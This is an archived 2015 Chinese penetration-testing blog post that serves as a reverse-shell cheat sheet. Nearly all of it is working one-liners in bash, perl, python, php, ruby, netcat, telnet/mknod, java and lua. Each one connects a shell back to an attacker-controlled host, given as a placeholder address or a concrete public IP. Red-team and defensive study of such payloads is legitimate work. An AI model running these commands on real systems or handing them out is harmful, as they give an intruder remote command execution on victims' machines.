---
title: 渗透过程中的端口反弹
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/GetShellls.html
published_at: '2015-09-18'
archived_at: '2026-12-29'
category: 13-network-system
tags:
- bind
- shell
summary: 反弹的各种姿势。bash版本：1bash -i >& /dev/tcp/10.0.0.1/8080 0>&1 注意这个是由解析shell的bash完成，所以某些情况下不支持 perl版本:1perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_S...
license: 版权归原作者所有
content_hash: sha256:f22fe9f38ffe45f5f4c2a9504eb43965cb214e711b9d1a1794916ac961bef960
---

> **原文标题**：渗透过程中的端口反弹
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/GetShellls.html>
> **发布日期**：2015-09-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 反弹的各种姿势。

### bash版本：

```bash
bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
```

注意这个是由解析shell的bash完成，所以某些情况下不支持

### perl版本:

```perl
perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### python版本:

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

### php版本：

```php
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'
```

### ruby版本：

```ruby
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### nc版本：

```bash
nc -e /bin/sh 223.8.200.234 1234
```

### nc不使用-e：

```bash
mknod /tmp/backpipe p
/bin/sh 0</tmp/backpipe | nc attackerip listenport 1>/tmp/backpipe
```

### mknod:

```bash
mknod backpipe p && telnet 173.214.173.151 8080 0backpipe
```

### java版本：

```java
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/202.103.243.122/2002;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

### lua版本：

```bash
lua -e "require('socket');require('os');t=socket.tcp();t:connect('202.103.243.122','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
```
